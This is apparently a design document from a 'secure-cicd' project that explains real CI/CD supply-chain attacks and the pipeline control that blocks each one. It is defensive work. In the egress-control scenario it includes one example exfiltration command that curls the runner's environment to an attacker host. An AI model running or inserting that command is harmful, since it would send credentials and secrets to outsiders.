# Attack Scenarios — What secure-cicd Prevents, and What Happens Without Each Check

This document walks through real-world attack scenarios, maps each to the secure-cicd control that stops it, and explains the failure mode if that control is absent. Use it to understand *why* each check exists and what breaks when it's removed.

## How to read this

Each entry follows the same structure:

- **Attack** — what happened in a real incident (or a realistic equivalent)
- **The control** — where it lives in secure-cicd
- **How it prevents the attack** — the mechanism
- **If absent** — what breaks, and what the blast radius looks like

---

## 1. Compromised third-party Action (supply chain via workflow code)

### Real attack: tj-actions/changed-files (March 2025)

Attackers compromised a maintainer's personal access token, pushed a malicious commit to `tj-actions/changed-files`, and **retagged every release tag** (`v1`, `v39`, etc.) to point to the malicious commit. Any workflow that used `tj-actions/changed-files@<tag>` — over 23,000 repositories — suddenly ran attacker-controlled code inside its CI runner. The payload dumped all CI runner environment variables and secrets to the workflow logs. (Sources: Wiz, StepSecurity, Palo Alto Unit 42, GitGuardian.)

### The control

| File | Line(s) | Control |
|------|---------|---------|
| `.github/workflows/ci-secure.yml` | 33, 38, 44, 72, 83, 105, 110, 113, 132, 142, 149, 156 | All `uses:` references are pinned to specific versions |
| `.github/workflows/sbom.yml` | 34, 42, 49, 79, 85 | Same for SBOM workflow |
| `.github/workflows/dependency-review.yml` | 13, 23, 26 | Same for PR gate |
| `.github/CODEOWNERS` | repo root | Security-team approval required for workflow/policy changes |

### How it prevents the attack

- **Pinned versions** (`actions/checkout@a81bbbf8653893c4e67da619e5022459e6491b68 # v4.1.1`) lock each Action to a specific release. If an Action is later compromised and its tags retagged to a malicious commit, your workflow keeps running the last known-good version.
- **CODEOWNERS** requires security-team review before any workflow file or `policy.yaml` can be modified, so an attacker can't swap in a malicious Action via a PR without review.

**PLAN.md flags** resolving all `uses:` to full commit SHAs (not just tags) as a pre-production to-do. Tags can be retagged; commit SHAs are immutable.

### If absent

You'd be running `tj-actions/changed-files@v39` (or any tag) blindly. If that tag is retagged to a malicious commit, attacker code executes with your job's full permissions — including `GITHUB_TOKEN`, any OIDC AWS role assumption, and all repository secrets. Secrets get dumped to logs, exfiltrated, or used to pivot into your cloud account. The Codecov incident (below) shows what happens when a trusted CI tool turns malicious: **hundreds of customer networks were breached through a single compromised uploader.**

---

## 2. Secrets committed to git history

### Real attack: credential sprawl in repositories

Every year, thousands of repositories accidentally commit AWS keys, database passwords, API tokens, and private keys. Git retains history forever, so even deleting the file in a later commit doesn't remove it from the `.git` objects. Attackers scan public repos continuously for freshly committed secrets.

### The control

| File | Line(s) | Control |
|------|---------|---------|
| `.github/workflows/ci-secure.yml` | 37–41 | gitleaks scans full git history (`fetch-depth: 0`) and PR diffs |
| `.gitleaks.toml` | repo root | Custom gitleaks rules tuned for this repo |
| GitHub repo settings | Settings > Security | GitHub Secret Scanning + push protection (enabled manually) |

### How it prevents the attack

- **gitleaks** with `fetch-depth: 0` clones the full history, so it can detect secrets buried in old commits, not just the current diff.
- **Push protection** blocks the push before the secret ever enters the repository.

### If absent

A developer accidentally commits `.env` with `AWS_SECRET_ACCESS_KEY`. That key is now in git history forever. Any attacker who clones the repo (or monitors public repos) can use it to access your AWS account, pull/push ECR images, or launch resources billed to you. Rotating the key is required, but you may not know it leaked until you see the bill — or the breach.

---

## 3. Active (exploitable) secrets vs. regex noise

### Real attack: verified secret exfiltration

A regex-based scanner flags every string that *looks* like a key, drowning developers in false positives. Real attackers know the difference: they test which secrets actually work. A scanner that only reports unverified patterns misses the secrets that matter.

### The control

| File | Line(s) | Control |
|------|---------|---------|
| `.github/workflows/ci-secure.yml` | 44–49 | trufflehog with `--only-verified --fail` |

### How it prevents the attack

`--only-verified` contacts the provider (e.g., AWS, Slack, Stripe) to confirm the secret is active before reporting it. `--fail` fails the pipeline if any verified secret is found. This prioritizes real, exploitable credentials over noise.

### If absent

You get hundreds of false-positive "secret" alerts, teams start ignoring them, and a genuine verified AWS key slips through because it was buried in the noise. Attackers only need one valid key.

---

## 4. Long-lived static AWS keys stored in GitHub Secrets

### Real attack: classic IAM key theft

The traditional pattern: create an IAM user, generate `AWS_ACCESS_KEY_ID` / `AWS_SECRET_ACCESS_KEY`, paste both into GitHub Secrets. The key is valid from every network until someone manually deletes it. It can leak through:
- A compromised workflow dependency (tj-actions style)
- A debug step that dumps the environment
- A malicious PR that exfiltrates secrets
- A laptop where the key was created

Once stolen, the key works until rotation — which humans often forget. (Sources: AWS Builder Center, GitHub Docs.)

### The control

| File | Line(s) | Control |
|------|---------|---------|
| `.github/workflows/ci-secure.yml` | 11, 131–135 | OIDC via `aws-actions/configure-aws-credentials`; `id-token: write` only on the build job |
| `README.md` | lines 70–72 | Documents that AWS OIDC is used instead of static keys |

### How it prevents the attack

No static AWS key exists in GitHub Secrets. On each run, GitHub mints a short-lived OIDC token describing the run (repo, branch, workflow). AWS STS verifies it against the role's trust policy and exchanges it for temporary credentials (~1 hour). Nothing long-lived is stored, nothing to rotate, nothing useful to steal from repository settings.

### If absent

You store `AWS_ACCESS_KEY_ID` / `AWS_SECRET_ACCESS_KEY` in GitHub Secrets. A compromised Action (scenario 1) or a malicious PR step reads `env` and exfiltrates both values. The attacker now has your AWS credentials from every network, valid indefinitely, with whatever permissions that IAM user has. CloudTrail shows "an IAM user acted" but can't tell you which workflow run or commit.

---

## 5. Dependency confusion / typosquatting / unapproved packages

### Real attack: dependency confusion (Alex Birsan, 2021)

A researcher published counterfeit packages to npm, PyPI, and RubyGems using the same names as internal dependencies of Apple, Microsoft, Tesla, Shopify, and 33+ other companies. Package managers automatically downloaded the higher-versioned public packages — no developer error required. (Sources: Ars Technica, Sonatype.)

### Real attack: typosquatting @azure scope (2022)

An attacker created malicious npm packages dropping the `@azure` scope (e.g., `core-tracing` instead of `@azure/core-tracing`), relying on developers omitting the scope. High version numbers (99.10.9) also suggested dependency confusion targeting internal networks. (Source: JFrog.)

### The control

| File | Line(s) | Control |
|------|---------|---------|
| `.github/workflows/dependency-review.yml` | 26–28 | Dependency Review blocks new/vulnerable dependencies on PRs |
| `scripts/check_approved_packages.py` | repo root | Allow-list gate: every declared package must be in `policy.yaml` |
| `.github/security/policy.yaml` | repo root | Version-controlled `approved_packages.node` / `approved_packages.python` |
| `.github/workflows/ci-secure.yml` | 88–89 | Policy gate runs in CI as a step |

### How it prevents the attack

- **Allow-list** (`check_approved_packages.py`): unknown packages fail CI by default. A typosquatted or dependency-confused package (`core-tracing`, `gxm-reference-web-auth-server`) is not in `approved_packages.node` / `approved_packages.python`, so the build fails before the package is ever installed in production.
- **Dependency Review**: catches new or vulnerable dependencies introduced in a PR before merge.
- **policy.yaml** is version-controlled and requires security-team review (CODEOWNERS) to change, so an attacker can't sneak a package onto the allow-list without review.

### If absent

A developer adds `express@latest` or mistypes `@azure/core-tracing` as `core-tracing`. A malicious package with the same name gets installed and runs `postinstall` scripts that exfiltrate environment variables, install a reverse shell, or steal AWS credentials. The package appears legitimate because it was installed via `npm install`.

---

## 6. Known vulnerabilities in dependencies and container images

### Real attack: Log4Shell (2021)

A critical vulnerability in Log4j (a ubiquitous Java logging library) allowed remote code execution. Organizations that didn't know they used Log4j — or didn't scan for it — were exploited at scale. The lesson: you can't fix what you don't know you have.

### The control

| File | Line(s) | Control |
|------|---------|---------|
| `.github/workflows/ci-secure.yml` | 71–80 | Trivy filesystem scan (`vuln,secret,license`), `exit-code: '1'` on CRITICAL/HIGH |
| `.github/workflows/ci-secure.yml` | 141–146 | Trivy image scan on the built Docker image |
| `.github/workflows/sbom.yml` | 69–76 | Image scan again in SBOM pipeline |
| `.trivyignore` | repo root | Reviewed, time-bound exceptions (reason + owner + expiry) |

### How it prevents the attack

Trivy scans dependencies and the container image for known CVEs. `exit-code: '1'` fails the build on CRITICAL/HIGH vulnerabilities, so a vulnerable dependency never reaches production. `.trivyignore` documents exceptions with owner and expiry, so ignored vulnerabilities are auditable, not forgotten.

### If absent

A transitive dependency with a published CVE (e.g., a vulnerable Express or Flask version) is pulled into your image. The image is built and deployed. Attackers scan the internet for services running vulnerable versions and compromise them. You only find out during incident response — after the breach.

---

## 7. Artifact tampering / unverifiable build origin

### Real attack: Codecov (April 2021)

Attackers modified Codecov's Bash Uploader script, which was then served to thousands of customers. The malicious script exfiltrated CI environment variables — including secrets — to an attacker-controlled server. Customers had no way to verify the uploader they downloaded was the one Codecov intended. (Source: Codecov post-mortem, CISA alert.)

### The control

| File | Line(s) | Control |
|------|---------|---------|
| `.github/workflows/sbom.yml` | 84–86 | Build provenance attestation (SLSA L1) via `actions/attest-build-provenance` |
| `.github/workflows/sbom.yml` | 33–39 | SBOM (CycloneDX) generation |
| `.github/workflows/sbom.yml` | 48–52 | SBOM attached to release |
| `.github/workflows/ci-secure.yml` | 148–159 | Image SBOM uploaded as artifact |

### How it prevents the attack

- **SBOM** (CycloneDX): the "ingredient list" — what components and versions are inside the artifact. Enables vulnerability response ("am I affected by this CVE?").
- **Provenance attestation**: answers "which builder ran which build definition, from which source, to produce this digest?" An artifact built on a developer's laptop or by an attacker can't produce valid provenance from the GitHub Actions build platform. Downstream verification rejects it.
- Per OWASP and SLSA guidance: SBOM, provenance, and signatures are complementary — none substitutes for another.

### If absent

An attacker (or a compromised developer workstation) builds a container image with a backdoor, tags it `secure-cicd:abc123`, and pushes it to your registry. Without provenance and SBOM, you have no cryptographic evidence of who built it, from what source, or what's inside. You deploy the backdoored image to production.

---

## 8. Vulnerabilities disclosed after the build

### Real attack: "clean at build, exploited later"

An image is built on Monday with no known vulnerabilities. On Wednesday, a new CVE is published for a library inside that image. The image is already running in production. Without rescan, you don't know you're exposed.

### The control

| File | Line(s) | Control |
|------|---------|---------|
| `.github/workflows/sbom.yml` | 8–9 | Weekly cron rescan (`0 2 * * 0`) of stored SBOMs against updated vulnerability DB |

### How it prevents the attack

Every Sunday, stored SBOMs are re-scanned against the updated vulnerability database. If a new CVE affects a previously-built artifact, the rescan flags it, and you can patch or roll back before attackers exploit it.

### If absent

Your production image runs a library with a CVE disclosed last week. You have no signal that you're affected. Attackers scan for the vulnerable service and compromise it. You learn about it from an incident, not from your own tooling.

---

## 9. Data exfiltration from a compromised job step

### Real attack: tj-actions/changed-files (again)

The malicious Action dumped runner memory (including secrets) to logs. If the job had unrestricted egress, the payload could have `curl`'d those secrets to an attacker-controlled external server instead of just printing them to logs.

### The control

| File | Line(s) | Control |
|------|---------|---------|
| `.github/workflows/ci-secure.yml` | 23–30 | step-security/harden-runner with `egress-policy: block` and `allowed-endpoints` allowlist |
| Same pattern | sbom.yml, dependency-review.yml | Applied to all workflows |

### How it prevents the attack

`egress-policy: block` blocks all outbound connections except the allowlisted endpoints (`api.github.com`, `registry.npmjs.org`, `pypi.org`, etc.). A compromised step can't exfiltrate secrets to `attacker.com:443` — the connection is dropped.

### If absent

A compromised Action reads `GITHUB_TOKEN` and AWS OIDC credentials from the runner environment, then `curl -d "$(env)" https://attacker.com/steal`. The egress is unrestricted, so the request succeeds. Your secrets are now in the attacker's hands, and you may not notice until you review logs — which may already have been overwritten.

---

## 10. Cache poisoning between builds

### Real attack: cache poisoning (SLSA isolation principle)

A malicious or compromised build writes a poisoned artifact to the shared cache. The next "trusted" build pulls from that cache and incorporates the poisoned output, believing it's clean.

### The control

| File | Line(s) | Control |
|------|---------|---------|
| `README.md` | Architecture table | "no cache in publish workflows" design principle |
| `.github/workflows/ci-secure.yml` | — | build job has no `actions/cache` step |

### How it prevents the attack

Publish and build jobs don't use `actions/cache`, so no build can influence a subsequent build through cached artifacts. Each build starts from a clean slate.

### If absent

A compromised dependency-install step poisons the `node_modules` cache with a backdoored package. The next production build restores that cache and ships the backdoor. SLSA isolation requirements call this out explicitly: build output must not depend on cache controlled by another build.

---

## 11. Vulnerabilities in first-party code (not just dependencies)

### Real attack: injection in your own code

Dependency scanners only find flaws in third-party libraries. SQL injection, insecure deserialization, hardcoded credentials, and broken authentication in your own `src/index.js` or `app.py` are invisible to SCA.

### The control

| File | Line(s) | Control |
|------|---------|---------|
| `.github/workflows/ci-secure.yml` | 104–115 | CodeQL SAST for JavaScript and Python |

### How it prevents the attack

CodeQL performs static analysis on your first-party code, finding injection, cryptography, authentication, and other flaws that dependency scanners can't see.

### If absent

Your Node.js app concatenates user input into a database query. Dependency scans come back clean (all libraries are patched), but an attacker exploits SQL injection to exfiltrate your user database. CodeQL would have flagged the taint flow in CI.

---

## 12. Ungoverned exception handling

### Real alert fatigue: ignoring everything

When every scan failure is treated equally and exceptions are undocumented, teams start clicking "ignore" on everything. Real vulnerabilities get lost in the noise.

### The control

| File | Line(s) | Control |
|------|---------|---------|
| `.trivyignore` | repo root | Exceptions require reason + owner + expiry; reviewed by security team |

### How it prevents the attack

Exceptions aren't permanent or anonymous. An expired exception automatically stops being honored, forcing re-review. The security team knows exactly which vulnerabilities are accepted and why.

### If absent

A developer adds a local `.trivyignore` entry with no reason, owner, or expiry to make CI pass. A CRITICAL vulnerability is silently ignored forever. Six months later, that vulnerability is exploited in production, and nobody knows it was deliberately accepted.

---

## Summary: the control-to-threat map

| Attack scenario | secure-cicd control | If absent |
|-----------------|---------------------|-----------|
| Compromised Action / tag retagging | Pinned `uses:`, CODEOWNERS | Attacker code runs with full job permissions; secrets leaked |
| Secret committed to git | gitleaks + push protection | Key in history forever; cloud account compromised |
| Unverified secret noise | trufflehog `--only-verified` | Real key buried in false positives; missed |
| Static AWS key theft | OIDC (no static keys) | Long-lived key leaked; usable from anywhere |
| Dependency confusion / typosquatting | Allow-list gate + Dependency Review | Malicious package installed and executed |
| Known CVE in dep/image | Trivy fs + image scan | Vulnerable image deployed; exploited |
| Post-build CVE disclosure | Weekly SBOM rescan | Running vulnerable image unknowingly |
| Artifact tampering / unknown origin | SBOM + SLSA provenance | Backdoored image deployed; no proof of origin |
| Secret exfiltration to external server | harden-runner egress allowlist | Secrets `curl`'d to attacker server |
| Cache poisoning | No cache in publish | Poisoned cache ships backdoor to production |
| First-party code vulns | CodeQL SAST | SQL injection / auth flaws ship to production |
| Silent vulnerability acceptance | `.trivyignore` with reason/owner/expiry | CRITICAL vuln ignored forever; exploited |

## Bottom line

Each control in this project exists because a real attack has succeeded in the absence of exactly that control. Removing any one of them reopens a specific, demonstrated attack path. The project is not "over-checked" — it's layered so that if one control fails (e.g., a package slips past Dependency Review), another catches it (e.g., the allow-list gate, or Trivy's CVE scan, or the SBOM for later response).

## Sources referenced

- Wiz: GitHub Action tj-actions/changed-files supply chain attack (CVE-2025-30066)
- StepSecurity: harden-runner detection of tj-actions compromise
- GitGuardian: Compromised tj-actions/changed-files analysis
- Palo Alto Unit 42: GitHub Actions Supply Chain Attack (Coinbase / tj-actions)
- Codecov: Bash Uploader Security Update & Post-Mortem (April 2021)
- CISA: Codecov Releases New Detections for Supply Chain Compromise
- Reuters: Codecov hackers breached hundreds of customer sites
- Ars Technica: Dependency confusion hit Apple, Microsoft, Tesla, 33 others
- Sonatype: Dependency hijacking breached 35 companies
- JFrog: Large-scale npm attack targeting @azure scope
- AWS Builder Center: Secretless CI/CD with GitHub Actions OIDC
- GitHub Docs: Configuring OIDC in Amazon Web Services
- OWASP CI/CD Security Cheat Sheet
- OWASP Software Supply Chain Security Cheat Sheet
- OWASP DevSecOps Guideline: Artifact Signing and Provenance
- SLSA v1.2 Build Requirements & Provenance spec
- SLSA: SBOM + SLSA
- Endor Labs: Build provenance in a software factory
- CSA Singapore: Advisory AD-2026-003 on securing software supply chains
